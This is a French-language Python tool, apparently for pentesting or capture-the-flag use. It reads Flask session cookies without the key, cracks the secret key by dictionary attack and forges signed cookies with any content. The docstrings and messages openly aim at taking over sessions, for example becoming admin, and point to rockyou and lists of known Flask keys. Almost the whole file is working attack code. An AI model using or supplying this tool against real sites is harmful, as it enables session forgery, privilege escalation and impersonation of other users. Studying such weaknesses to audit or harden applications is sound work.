"""Cookies de session Flask (signés, pas chiffrés) : décoder, casser la clé
secrète par dictionnaire, puis forger un cookie arbitraire.

Python pur -- reproduit la signature par défaut de Flask
(`itsdangerous.URLSafeTimedSerializer`, sel « cookie-session », HMAC-SHA1,
dérivation « hmac »). Aucune dépendance à Flask lui-même.

Un cookie Flask ressemble à `payload.timestamp.signature`. Le payload est
seulement SIGNÉ : tout le monde peut le lire. Si la clé secrète est faible,
on la retrouve et on peut alors se forger n'importe quelle session (passer
admin, changer d'identité...).
"""
from __future__ import annotations

import hashlib
import hmac
import json
import struct
import zlib
from base64 import urlsafe_b64decode, urlsafe_b64encode

_SALT = b"cookie-session"


def _b64d(s: str) -> bytes:
    s = s.encode() if isinstance(s, str) else s
    return urlsafe_b64decode(s + b"=" * (-len(s) % 4))


def _b64e(b: bytes) -> str:
    return urlsafe_b64encode(b).rstrip(b"=").decode()


def _derive_key(secret: bytes) -> bytes:
    # key_derivation='hmac' : clé = HMAC(secret, salt) en SHA1
    return hmac.new(secret, _SALT, hashlib.sha1).digest()


def _signature(secret: bytes, value: bytes) -> bytes:
    return hmac.new(_derive_key(secret), value, hashlib.sha1).digest()


def decode_payload(cookie: str) -> dict:
    """Lit le contenu d'un cookie de session Flask SANS la clé (il n'est pas
    chiffré). Renvoie le payload déjà déséralisé si possible."""
    cookie = cookie.strip().strip('"')
    if cookie.count(".") < 2:
        raise ValueError("ça ne ressemble pas à un cookie Flask (attendu payload.timestamp.signature)")
    payload_part = cookie.rsplit(".", 2)[0]
    compressed = payload_part.startswith(".")
    raw = _b64d(payload_part[1:] if compressed else payload_part)
    if compressed:
        raw = zlib.decompress(raw)
    try:
        data = json.loads(raw)
    except Exception:
        data = raw.decode("latin1")
    return {"payload": data, "compressé": compressed}


def _serialize_payload(payload) -> bytes:
    """Sérialise comme itsdangerous : JSON compact, et compression zlib si
    elle raccourcit (préfixe '.')."""
    raw = json.dumps(payload, separators=(",", ":"), sort_keys=True).encode()
    b64 = _b64e(raw)
    compressed = zlib.compress(raw)
    if len(compressed) < len(raw):
        return b"." + _b64e(compressed).encode()
    return b64.encode()


def _now_ts() -> bytes:
    import time
    return struct.pack(">Q", int(time.time())).lstrip(b"\x00") or b"\x00"


def sign(payload, secret: str) -> str:
    """Forge un cookie de session Flask signé avec `secret`."""
    body = _serialize_payload(payload)
    ts = _b64e(_now_ts()).encode()
    value = body + b"." + ts
    sig = _b64e(_signature(secret.encode(), value))
    return value.decode() + "." + sig


def verify(cookie: str, secret: str) -> bool:
    cookie = cookie.strip().strip('"')
    try:
        value, sig = cookie.rsplit(".", 1)
    except ValueError:
        return False
    expected = _signature(secret.encode(), value.encode())
    try:
        got = _b64d(sig)
    except Exception:
        return False
    return hmac.compare_digest(expected, got)


def crack(cookie: str, words: list[str]) -> dict:
    """Essaie chaque mot comme clé secrète jusqu'à ce que la signature du
    cookie soit valide."""
    cookie = cookie.strip().strip('"')
    try:
        value, _sig = cookie.rsplit(".", 1)
    except ValueError:
        return {"found": False, "error": "cookie mal formé"}
    tested = 0
    for w in words:
        tested += 1
        if verify(cookie, w):
            try:
                payload = decode_payload(cookie)["payload"]
            except Exception:
                payload = None
            return {"found": True, "secret": w, "essais": tested, "payload": payload,
                    "verdict": f"Clé secrète trouvée : « {w} ». Tu peux forger n'importe quel cookie."}
    return {"found": False, "essais": tested,
            "verdict": f"Aucune des {tested} clés testées ne valide ce cookie. Essaie une vraie "
                       "wordlist (rockyou), ou une liste de clés Flask connues."}
